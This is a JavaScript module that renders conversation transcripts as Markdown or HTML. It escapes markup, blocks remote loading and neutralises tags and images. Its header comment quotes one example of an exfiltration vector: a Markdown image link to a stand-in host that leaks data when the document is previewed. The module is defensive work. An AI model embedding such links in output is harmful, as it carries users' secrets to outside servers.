/**
 * A conversation as a document to read: Markdown, or one HTML page.
 *
 * WHAT A TRANSCRIPT CAN DO TO ITS READER
 *
 * The words in a session came from web pages, repositories and other people's
 * files as much as from the two parties talking. In the page that is dealt
 * with by never making markup out of any of it. Here a document is written
 * that some other program will render, so the same rule has to be carried into
 * the file:
 *
 *   - in HTML, every string is escaped, there is no script, and a policy in the
 *     head refuses to load anything at all;
 *   - in Markdown, what a tool said is fenced, with a fence longer than any in
 *     it. What a person or the model wrote stays Markdown, because that is what
 *     it is, with two things disarmed outside code: a raw tag, and a picture.
 *     `![](https://example.com/?q=...)` fetches its address the moment somebody
 *     opens a preview, which is the oldest way there is to carry a secret out
 *     of a document.
 *
 * The headings are passed in, because they are words and words live in the
 * markup.
 */

const FENCED = /(^|\n)( {0,3})(`{3,}|~{3,})[^\n]*\n[\s\S]*?\n {0,3}\3[`~]*[ \t]*(?=\n|$)/g;
const INLINE = /(`+)(?!`)[^\n]*?[^`\n]\1(?!`)/g;

const disarm = (text) => text
  .replace(/<(?=[A-Za-z/!?])/g, '&lt;')
  .replace(/!\[/g, '!\\[');

/** Apply `change` to what lies outside the matches of `pattern`. */
function outside(text, pattern, change) {
  let out = '';
  let at = 0;
  for (const match of text.matchAll(pattern)) {
    out += change(text.slice(at, match.index)) + match[0];
    at = match.index + match[0].length;
  }
  return out + change(text.slice(at));
}

/** Somebody's Markdown, safe to put in the middle of a longer document. */
export function safeMarkdown(text) {
  const rest = text.replace(FENCED, '');
  // A fence that never closes would swallow every message after this one.
  if (/(?:^|\n) {0,3}(?:`{3,}|~{3,})/.test(rest)) return fence(text);
  return outside(text, FENCED, (part) => outside(part, INLINE, disarm));
}

export function fence(text) {
  const longest = Math.max(2, ...Array.from(text.matchAll(/`+/g), (run) => run[0].length));
  const marks = '`'.repeat(longest + 1);
  return `${marks}text\n${text}\n${marks}`;
}

/**
 * @param {{heading: string, text: string, kind: string, time?: string}[]} items
 * @param {{title: string, picture: string}} words
 */
export function toMarkdown(items, words) {
  const parts = [`# ${words.title}`];
  for (const item of items) {
    parts.push(`## ${item.heading.replace(/[\r\n]+/g, ' ').replace(/[<`]/g, '')}`);
    if (item.time) parts.push(`*${item.time.replace(/[^\w:.+ -]/g, '')}*`);
    if (item.kind === 'picture') parts.push(`*${words.picture}*`);
    else parts.push(item.kind === 'text' ? safeMarkdown(item.text) : fence(item.text));
  }
  return `${parts.join('\n\n')}\n`;
}

const escape = (text) => String(text).replace(/[&<>"']/g, (letter) => `&#${letter.charCodeAt(0)};`);

const STYLE = `:root{color-scheme:light dark}
body{font:16px/1.6 system-ui,sans-serif;max-width:52rem;margin:2rem auto;padding:0 1rem}
article{border-top:1px solid #8885;padding:.8rem 0}
h1{font-size:1.4rem}h2{font-size:.95rem;margin:0 0 .4rem}
time{color:#888;font-weight:400;margin-inline-start:.6rem}
.t{white-space:pre-wrap;overflow-wrap:anywhere;margin:0}
pre{white-space:pre-wrap;overflow-wrap:anywhere;font:.84rem/1.5 ui-monospace,Consolas,monospace;background:#8882;padding:.7rem;border-radius:6px;margin:0}`;

export function toHtml(items, words) {
  const body = items.map((item) => {
    const time = item.time ? `<time>${escape(item.time)}</time>` : '';
    const text = item.kind === 'picture' ? `<p class="t"><em>${escape(words.picture)}</em></p>`
      : item.kind === 'text' ? `<p class="t">${escape(item.text)}</p>` : `<pre>${escape(item.text)}</pre>`;
    return `<article><h2>${escape(item.heading)}${time}</h2>${text}</article>`;
  }).join('\n');
  return `<!doctype html>
<html lang="${escape(words.lang)}"><head><meta charset="utf-8">
<meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline'">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>${escape(words.title)}</title><style>${STYLE}</style></head>
<body><h1>${escape(words.title)}</h1>
${body}
</body></html>
`;
}
